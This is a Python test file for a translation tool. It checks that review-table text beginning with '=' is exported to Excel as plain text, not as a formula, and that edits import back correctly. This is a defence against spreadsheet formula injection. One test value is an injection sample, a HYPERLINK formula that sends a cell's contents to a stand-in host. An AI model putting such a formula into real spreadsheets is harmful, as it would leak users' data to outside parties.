"""导出的复核表里，以「=」开头的原文和译文是文字，不是公式；改过以后能导回来。"""

from __future__ import annotations

import base64
import io

from docx import Document
from openpyxl import load_workbook

from core.formats.cad import cad_review
from tests.test_review_edit import OVERRIDE, ReviewEditHarness

ARROW = "=> 注意安全事项"
LINK = '=HYPERLINK("http://example.invalid/?x="&A1,"打开")'


class ReviewExportFormulaTextTests(ReviewEditHarness):
    def test_text_starting_with_equals_survives_export_and_import(self) -> None:
        path = self.root / "说明.docx"
        document = Document()
        document.add_paragraph("钢筋混凝土")
        document.add_paragraph(ARROW)
        document.save(path)
        OVERRIDE[ARROW] = "=> Safety notes"
        task_id = self._run("word", path)["task_id"]
        data = self.client.get(f"/api/tasks/{task_id}/review-edit/export").content

        workbook = load_workbook(io.BytesIO(data))
        for sheet in workbook.worksheets:
            for row in sheet.iter_rows():
                assert [cell.coordinate for cell in row if cell.data_type == "f"] == [], sheet.title
        sheet = workbook["全部译文"]
        edit_col = [cell.value for cell in sheet[1]].index("改成") + 1
        for row in range(2, sheet.max_row + 1):
            sheet.cell(row, edit_col).value = f"Corrected {row}"
        buffer = io.BytesIO()
        workbook.save(buffer)
        response = self.client.post(
            f"/api/tasks/{task_id}/review-edit/import",
            json={"data": base64.b64encode(buffer.getvalue()).decode()},
        )
        assert response.status_code == 200, response.text
        rows = self._page(task_id)["files"][0]["rows"]
        assert {row["source"]: row["current"].split()[0] for row in rows} == {"钢筋混凝土": "Corrected", ARROW: "Corrected"}


def test_cad_review_table_keeps_text_as_text() -> None:
    rows = [("普通文字", "Texte"), (LINK, "Ouvrir"), ("= 3 件", "= 3 pièces")]
    review = {"files": [{"key": "k", "name": "plan.dxf", "rows": [
        {"source": source, "translation": target, "original": target, "status": "review", "count": 1}
        for source, target in rows
    ]}]}
    workbook = load_workbook(io.BytesIO(cad_review.export_workbook(review)))
    for sheet in workbook.worksheets:
        assert not [cell.coordinate for row in sheet.iter_rows() for cell in row if cell.data_type == "f"]
        for index in range(2, 5):
            sheet.cell(index, 3).value = f"Corrigé {index}"
    buffer = io.BytesIO()
    workbook.save(buffer)
    changes = cad_review.parse_workbook(review, buffer.getvalue())
    assert changes == {"k": {source: f"Corrigé {index}" for index, (source, _) in enumerate(rows, start=2)}}
